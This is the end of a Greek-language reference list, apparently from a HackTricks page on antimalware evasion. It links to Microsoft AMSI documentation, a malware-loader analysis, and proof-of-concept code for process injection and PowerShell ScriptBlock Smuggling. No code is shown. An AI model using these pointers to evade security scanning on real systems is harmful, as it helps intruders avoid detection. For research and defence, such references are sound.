- [53] [Microsoft Learn – Μέθοδος IAntimalware::Scan](https://learn.microsoft.com/en-us/windows/win32/api/amsi/nf-amsi-iantimalware-scan)
- [54] [Zscaler ThreatLabz - Τεχνική ανάλυση του 2CLoader](https://zscaler.com/blogs/security-research/2cloader-new-malware-loader-delivering-vidar-and-remus)
- [55] [Επισκόπηση του tprtdll-Injection και καταγραφή των εξαγόμενων συναρτήσεων](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/README.md)
- [56] [PoC αυτοέγχυσης Trusted-twin](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_self.cpp)
- [57] [PoC έγχυσης μεταξύ διεργασιών Trusted-twin](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_cross.cpp)
- [58] [Ερευνητική εργασία για το ScriptBlock Smuggling](https://www.mdpi.com/2624-800X/4/2/8)
- [59] [PoC για λαθραία μεταφορά ScriptBlock του BC-SECURITY στο PowerShell](https://github.com/BC-SECURITY/ScriptBlock-Smuggling/blob/main/ScriptBlockSmuggling.ps1)
- [60] [ανάλυση του iPurple για τη λαθραία μεταφορά ScriptBlock](https://ipurple.team/2026/11/11/scriptblock-smuggling/)

{{#include ../banners/hacktricks-training.md}}
